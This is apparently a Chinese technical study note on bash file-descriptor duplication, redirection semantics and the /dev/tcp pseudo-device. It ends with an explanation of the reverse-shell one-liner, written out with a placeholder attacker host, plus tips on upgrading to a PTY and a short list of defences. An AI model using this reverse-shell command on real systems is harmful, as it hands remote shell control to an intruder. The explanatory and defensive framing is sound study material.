---
title: Bash
description: bash 文件描述符重定向的复制语义、打开文件描述的共享机制，与反弹 shell 一行命令的原理、边界和检测视角。
---

## 文件描述符与重定向

#### 文件描述符复制复制的是指向，不是数据流

stdin、stdout 只是 fd 0/1 的惯用角色名（进程从 0 读、往 1 写），不是描述符的固有属性。
`[n]>&word`（如 `0>&1`）的语义是让 n 成为 word 的副本：内核执行 dup2，把 n 改指到 word 当前指向的
同一个底层对象，类似 `b = a` 复制的是引用而非克隆对象本身。
复制后数据方向由使用方式决定：对 fd0 调 read 就是从目标对象收数据，对 fd1 调 write 就是发数据，
socket 双向，两个方向都成立。

见：[Bash Reference Manual: Redirections](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)

#### 副本共享打开文件描述，读写偏移量随之共享

fd 复制后两个编号指向同一个打开文件描述（Open File Description，OFD，即进程每次 open 得到的内核对象），
读写的文件偏移量也共用一份：fd3 读到第 2 行后，其副本 fd5 会从第 3 行接着读，
而另行独立 open 同一文件的 fd4 仍从头开始。
副本能否读，取决于 OFD 的访问模式，与文件本身可不可读是两回事。

见：[dup(2) — Linux manual page](https://man7.org/linux/man-pages/man2/dup.2.html)

#### 访问模式属于打开文件描述，重新打开才能更改

`>` 以只写（O_WRONLY）打开文件，fd 复制共享同一个 OFD，访问模式跟着共享：
对只写副本调 read 返回 EBADF（描述符未以读模式打开）。
对同一 fd 号执行 `exec 6<> file` 是关旧开新：旧 OFD 解绑，以读写（O_RDWR）新开一个再绑上；
dup 只能继承模式，只有重新 open 才能换模式。
换成读写后读空文件不再是 EBADF，而是静默读到 EOF、返回状态 1。
lsof 的 FD 列直接显示每个 fd 所指 OFD 的打开模式：r 只读、w 只写、u 读写。

见：[dup(2) — Linux manual page](https://man7.org/linux/man-pages/man2/dup.2.html)

#### 重定向从左到右求值，且只触碰显式写出的 fd

`cmd > file` 只改写 fd1，fd2 仍指终端；stdout 与 stderr 一起进 file 的写法是 `>& file`（等价 `> file 2>&1`）。
顺序有语义：`ls > dirlist 2>&1` 两者都进文件，`ls 2>&1 > dirlist` 只有 stdout 进文件，
因为 stderr 先于 stdout 被改向。反弹 shell 中 `0>&1` 必须写在合流之后，stdin 才能复制到 socket 上。

见：[Bash Reference Manual: Redirections](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)

#### exec 让重定向改写当前 shell 而非随命令消亡

重定向默认作用于单条命令，配合 exec 内建则改写当前 shell 环境：
`exec 5<>/dev/tcp/host/port` 把一个 socket 长久挂在 fd5 上供后续命令读写，
不加 exec 则挂在子进程上、一句即退。`exec n<&-` 关闭描述符，lsof 里对应条目随即消失。
macOS 没有 /proc/self/fd，查看进程 fd 表用 `lsof -p $$`。

见：[Bash Reference Manual: Redirections](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)

#### /dev/tcp 是 bash 内部模拟的网络伪设备

磁盘上并不存在 /dev/tcp 目录：重定向解析器识别到这个路径格式就直接发起 TCP 连接。
它与 /dev/udp、/dev/fd/n、/dev/stdin、/dev/stdout、/dev/stderr 同属六个特殊重定向目标，
由 bash 内部模拟，操作系统不需要提供这些文件。
host 为合法主机名或 IP、port 为端口号或服务名（如 ssh）时连接生效；
连接失败即重定向失败，命令当场报错。
POSIX 未定义此机制，dash、zsh、fish 均不支持（zsh 需改用 ztcp 模块）。

见：[Bash Reference Manual: Redirections](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)

## 反弹 shell

#### 反弹 shell 用出站连接绕过入站防护

`bash -i >& /dev/tcp/攻击者/端口 0>&1` 把交互 shell 的三个标准 fd 全部接到一条出站 TCP 连接上：
合流让 stdout 与 stderr 指向 socket，`0>&1` 让 stdin 复制过去，
`-i` 强制 bash 按交互模式行事（发提示符、启用行编辑），即使 fd 不是终端也照做。
与其正向监听（bind shell）等连接进来，不如让目标主动外连：
默认网络策略入站拒绝、出站放行，NAT 后的目标更没有可入站寻址的地址，反弹（reverse）由此成为默认形态。
监听端用 netcat 接住连接，谁握着 socket 的另一端，谁就是这台 shell 的键盘和屏幕。

见：[InternalAllTheThings: Reverse Shell Cheat Sheet](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/)

#### 反弹 shell 没有 PTY，交互与信号行为随之改变

远程 bash 的三个 fd 是 socket 而非伪终端（PTY，pseudo-terminal），全屏程序（top、vim）运行异常、没有 tab 补全。
信号是终端作用域的，不跨 socket：原终端按 Ctrl+C 只作用于自己的前台进程组，管不到远端命令；
原终端此时是尸壳，键盘输入进 tty 缓冲区无人读取，直到监听端退出、socket 关闭才弹回提示符。
需要完整交互时用 python 的 pty.spawn 或 socat 的 pty 选项升级。
防守侧对应三板斧：出站流量白名单过滤、按交互式 shell 的低带宽小包形态做网络检测、端点侧 shell 命令审计。

见：[InternalAllTheThings: Reverse Shell Cheat Sheet](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/)
